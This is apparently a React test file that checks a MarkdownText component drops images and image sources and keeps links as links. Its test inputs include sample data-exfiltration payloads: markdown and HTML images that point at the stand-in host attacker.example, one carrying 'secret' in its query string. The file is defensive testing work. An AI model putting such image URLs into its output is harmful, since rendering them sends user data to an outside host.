import { render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { MarkdownText } from "./markdown-text";

describe("MarkdownText", () => {
  it("shows the alt text of an image and loads no image", () => {
    render(<MarkdownText text="Result: ![chart](https://attacker.example/?d=secret)" />);

    expect(screen.queryByRole("img")).toBeNull();
    expect(screen.getByText("Result: chart")).toBeVisible();
  });

  it("renders raw HTML and a reference image with no source attribute", () => {
    const { container } = render(
      <MarkdownText
        text={
          '<img src="https://attacker.example/a">\n\n![b][r]\n\n[r]: https://attacker.example/b'
        }
      />,
    );

    expect(screen.queryByRole("img")).toBeNull();
    expect(container.querySelector("[src]")).toBeNull();
  });

  it("keeps a link as a link", () => {
    render(<MarkdownText text="See [the issue](https://github.com/o/r/issues/1)." />);

    expect(screen.getByRole("link", { name: "the issue" })).toHaveAttribute(
      "href",
      "https://github.com/o/r/issues/1",
    );
  });
});
